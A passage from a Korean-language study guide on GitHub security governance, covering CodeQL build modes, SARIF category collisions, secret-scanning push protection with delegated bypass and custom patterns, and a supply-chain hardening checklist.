  4. 결과적으로 GitHub Secrets에 저장되는 장기 배포 토큰이 **0개**가 되며, 유출·로테이션 부담이 완전히 사라집니다.
- **Immutable Releases (불변 릴리스)**: 릴리스가 `published` 상태로 확정된 이후 해당 Git 태그와 첨부된 릴리스 바이너리 에셋의 수정·교체·삭제를 금지(또는 감사 강제)하여, 과거 정상 버전을 다운로드하던 사용자가 나중에 바꿔치기된 악성 바이너리를 받는 Post-Release Tampering 공격을 차단합니다.

---

## 13. GHAS, CodeQL 빌드 모드 & Secret Scanning 거버넌스

### 13.1 `codeql-action/init` 빌드 모드 (`none` vs `autobuild` vs `manual`)

GitHub CodeQL은 정적 분석 데이터베이스(CodeQL DB)를 생성하는 방식에 따라 3가지 `build-mode` 를 제공합니다. (2024~2026년 최신 CodeQL v3 기준)

| `build-mode` | 지원 언어 및 동작 방식 | 적용 시나리오 & 장단점 |
| :--- | :--- | :--- |
| **`none`** | **빌드/컴파일 없이** 소스코드 구문과 의존성만 직접 추출 (JS/TS, Python, Ruby, Go, Java, C# 지원 확대) | 빌드 도구·사설 아티팩트 서버 인증이 복잡한 프로젝트에서 설정 0으로 빠른 온보딩 가능. 단, C/C++ 등 일부 언어 미지원 및 Java/C# 의 일부 리플렉션/생성 코드 정밀도는 `manual` 대비 낮을 수 있음 |
| **`autobuild`** | `github/codeql-action/autobuild` 스텝이 프로젝트 파일(`pom.xml`, `build.gradle`, `.sln`)을 감지해 **자동 빌드 시도** | 표준 단일 프로젝트에 적합. 커스텀 코드 생성기나 다중 JDK 버전이 섞이면 실패 가능 |
| **`manual`** | `init` 과 `analyze` 사이에 사용자가 직접 `mvn package -DskipTests` 또는 `make` 명령 실행 | 사내 사설 Nexus/Artifactory 인증이 필요한 Java/C++/C# 모노레포의 최고 정확도 표준 |

```yaml
jobs:
  codeql:
    runs-on: ubuntu-latest
    permissions:
      security-events: write
      actions: read
      contents: read
    strategy:
      fail-fast: false
      matrix:
        include:
          - language: java-kotlin
            build-mode: manual
          - language: javascript-typescript
            build-mode: none
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: github/codeql-action/init@4dd16135b69a43b6c8efb853346f8437d92d3c93 # v3.28.1
        with:
          languages: ${{ matrix.language }}
          build-mode: ${{ matrix.build-mode }}
      - if: matrix.build-mode == 'manual'
        run: ./gradlew assemble --no-daemon
      - uses: github/codeql-action/analyze@4dd16135b69a43b6c8efb853346f8437d92d3c93 # v3.28.1
        with:
          # 매트릭스/모노레포 환경에서 category 미지정 시 결과 덮어쓰기(Alert Disappearing) 발생!
          category: "/language:${{ matrix.language }}"
```

### 13.2 SARIF `category:` 충돌과 Code Scanning Alert 사라짐 장애

모노레포에서 `service-a` (Trivy 컨테이너 스캔)와 `service-b` (Trivy 컨테이너 스캔)가 각각 `github/codeql-action/upload-sarif` 를 호출할 때 **`category:` 값을 다르게 지정하지 않으면** 치명적인 장애가 발생합니다.

- GitHub Code Scanning 은 동일한 `(branch, tool, category)` 조합으로 새 SARIF가 업로드되면 **"이 카테고리의 최신 스캔 결과로 전체 상태를 교체"** 합니다.
- 즉, `service-a` 에서 Critical CVE 5개가 탐지되어 Alert가 열렸더라도, 10초 뒤 같은 `category` 로 업로드된 `service-b` SARIF에 해당 CVE가 없으면 GitHub는 `service-a` 의 Alert 5개를 **자동 `Fixed` 처리해 닫아버립니다**!
- **해결 원칙**: 다중 서비스·다중 언어·다중 매트릭스 스캔 시 반드시 `category: "/service:${{ matrix.service }}/tool:trivy"` 처럼 **슬래시(`/`)로 구분된 고유 `category` 문자열**을 명시해야 모든 Alert가 독립 수명주기로 보존됩니다.

### 13.3 Secret Scanning Push Protection 바이패스 거버넌스 & Custom Patterns

- **Push Protection & Delegated Bypass(위임 승인 바이패스)**:
  - 개발자가 테스트용 모의 키나 오탐(False Positive) 때문에 불가피하게 Push Protection 차단을 우회해야 할 때, 일반 개발자가 마음대로 "It's used in tests" 를 눌러 우회할 수 있도록 두면 보안 통제가 무력화됩니다.
  - **Delegated Bypass** 정책을 활성화하면 특정 보안팀(Security Champions Role/Team)에게만 바이패스 승인 권한을 부여할 수 있습니다. 개발자가 우회를 요청하면 보안팀 검토자가 사유를 확인 후 승인(Allow)해야 푸시가 완료되며, 모든 요청·승인·거부 이력은 **Enterprise/Org Audit Log (`secret_scanning_push_protection.bypass_request_*`)** 에 영구 기록됩니다.
- **Custom Patterns (사용자 정의 시크릿 패턴)**:
  - 사내 전용 API 토큰(`ACME_LIVE_[A-Za-z0-9]{32}`), 내부 사설 인증서 헤더 등을 탐지하기 위해 조직/엔터프라이즈 단위로 정규식 패턴을 등록합니다.
  - **Before/After Secret Context & Dry Run**: 정규식만 등록하면 오탐이 폭증하므로 *Before secret* (예: `api_key\s*=\s*['"]`)과 *After secret* 문맥을 지정하고, **Dry Run** 모드로 기존 리포지토리들에 대해 시뮬레이션 결과를 검증한 뒤 최종 Publish 및 Push Protection 연동을 활성화합니다.

### 13.4 엔터프라이즈 보안 거버넌스 총정리 체크리스트 (Domain 3 시험 핵심)

1. **OIDC 신뢰 경계 강화**: 프로덕션 클라우드 IAM Role 신뢰 정책에는 `repository_owner` 나 `repo:` 만 적지 말고 반드시 **`environment:production`** 또는 **`job_workflow_ref`** 를 함께 검증해 Feature 브랜치나 Caller 리포지토리 우회를 차단합니다.
2. **Fork PR 안전 처리 공식**: 포크 PR 빌드·테스트는 권한 없는 `pull_request` 로 실행하고, 코멘트·라벨·아티팩트 후처리는 `workflow_run` 에서 격리 디렉토리(`path: ./untrusted`)와 `jq` 타입 검증으로만 처리합니다.
3. **Actions Policy 3종 세트**: 조직 설정에서 ① *Allow select actions* (`actions/*`, `github/*` 등 검증된 제작자만 허용), ② *Require actions to be pinned to a full-length commit SHA*, ③ *Workflow permissions: Read repository contents and packages permissions* + *Prevent GitHub Actions from creating or approving pull requests* 를 일괄 강제합니다.
4. **패키지·컨테이너 공급망 무결성**: `actions/attest-build-provenance` 로 SLSA Build Level 2/3 Provenance 를 생성해 OCI 레지스트리 또는 GitHub Attestations 에 저장하고, CD 배포 파이프라인(또는 Kubernetes Kyverno/Sigstore Admission Controller)에서 `@sha256:` 다이제스트 기준으로 `gh attestation verify` 를 통과한 아티팩트만 배포합니다.
5. **보안 스캔 게이팅 분리**: `actions/dependency-review-action` (신규 취약 의존성·금지 라이선스 PR 차단) + CodeQL `build-mode` 별 고유 SARIF `category:` + Secret Scanning Push Protection & Delegated Bypass 를 결합해 코드·의존성·시크릿 3중 방어선을 구축합니다.
